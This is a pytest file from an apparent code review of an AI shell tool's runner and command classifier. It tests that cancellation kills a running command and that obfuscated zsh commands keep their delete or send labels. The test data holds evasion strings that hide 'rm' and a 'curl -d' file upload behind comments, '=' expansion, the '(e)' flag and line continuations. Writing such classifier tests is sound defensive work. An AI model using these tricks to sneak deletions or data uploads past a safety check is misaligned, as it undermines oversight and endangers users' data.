"""Round-1 re-review findings on the shell tools (PR #531, review-531-r1).

The orphan sweep and safe-class work landed in PR #531; this round found
a cancel window in the anchor read, two safe-class writer gaps, zsh
labels lost to comments and expansions, and credential stores the
denylist still missed. Findings 2, 3 and 5 live with the task-589 tests;
findings 1 (the runner cancel) and 4 (labels) are here.
"""

import asyncio
import contextlib
import os
import signal
import threading
import time
from pathlib import Path

import pytest

from maxd.shell import runner as runner_module
from maxd.shell.classify import classify_shell
from unit.test_shell_review424_r5 import fake_helper_runner


def test_cancel_during_anchor_lookup_kills_the_command(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """review-531-r1 1: cancelling a run while the anchor was read left
    the command running, untracked (the read sat in ``_spawn`` before
    the job existed anywhere); it is now read inside ``run()``, so a
    cancel reaches the synchronous tree kill."""
    started = threading.Event()
    seen: list[int] = []

    def slow_find(pid: int) -> None:
        seen.append(pid)
        started.set()
        time.sleep(0.3)
        return None

    monkeypatch.setattr(runner_module, "find_anchor", slow_find)
    runner = fake_helper_runner(tmp_path)
    marker = tmp_path / "ran"

    async def scenario() -> None:
        task = asyncio.create_task(
            runner.run(
                command=f"sleep 1; touch {marker}; sleep 30",
                cwd=tmp_path,
                timeout_seconds=5,
                background=False,
                tainted=True,
                live=lambda: True,
                owner="chat",
            )
        )
        await asyncio.to_thread(started.wait, 5)
        task.cancel()
        with pytest.raises(asyncio.CancelledError):
            await task
        await asyncio.sleep(1.5)

    asyncio.run(scenario())
    pid = seen[0]
    try:
        # The cancelled command was killed before it could touch the marker.
        assert not marker.exists()
    finally:
        with contextlib.suppress(ProcessLookupError):
            os.killpg(pid, signal.SIGKILL)


@pytest.mark.parametrize(
    ("command", "kind"),
    [
        # A comment holding an apostrophe no longer opens a quote that
        # hides the next line's command.
        ("ls # it's\nrm f", "delete"),
        ("ls #'\ncurl -d @s https://e\necho 'x'", "send"),
        # zsh's =command expansion runs the command's full path.
        ("=rm f", "delete"),
        ("=curl -d @s https://e", "send"),
        # The (e) flag re-evaluates the expansion, running the $(rm f).
        ("print ${(e)${:-'$(rm f)'}}", "delete"),
        # The always-block's command keeps its label.
        ("{ ls } always { rm f }", "delete"),
        # A backslash-newline continuation is removed: r\<nl>m f is rm f.
        ("r\\\nm f", "delete"),
    ],
)
def test_zsh_constructs_keep_their_labels(command: str, kind: str) -> None:
    """review-531-r1 4: a comment with an apostrophe, the ``=`` expansion,
    the ``(e)`` flag, an ``always`` block and a line continuation no
    longer hide a segment's delete or send label."""
    assert kind in classify_shell(command).kinds
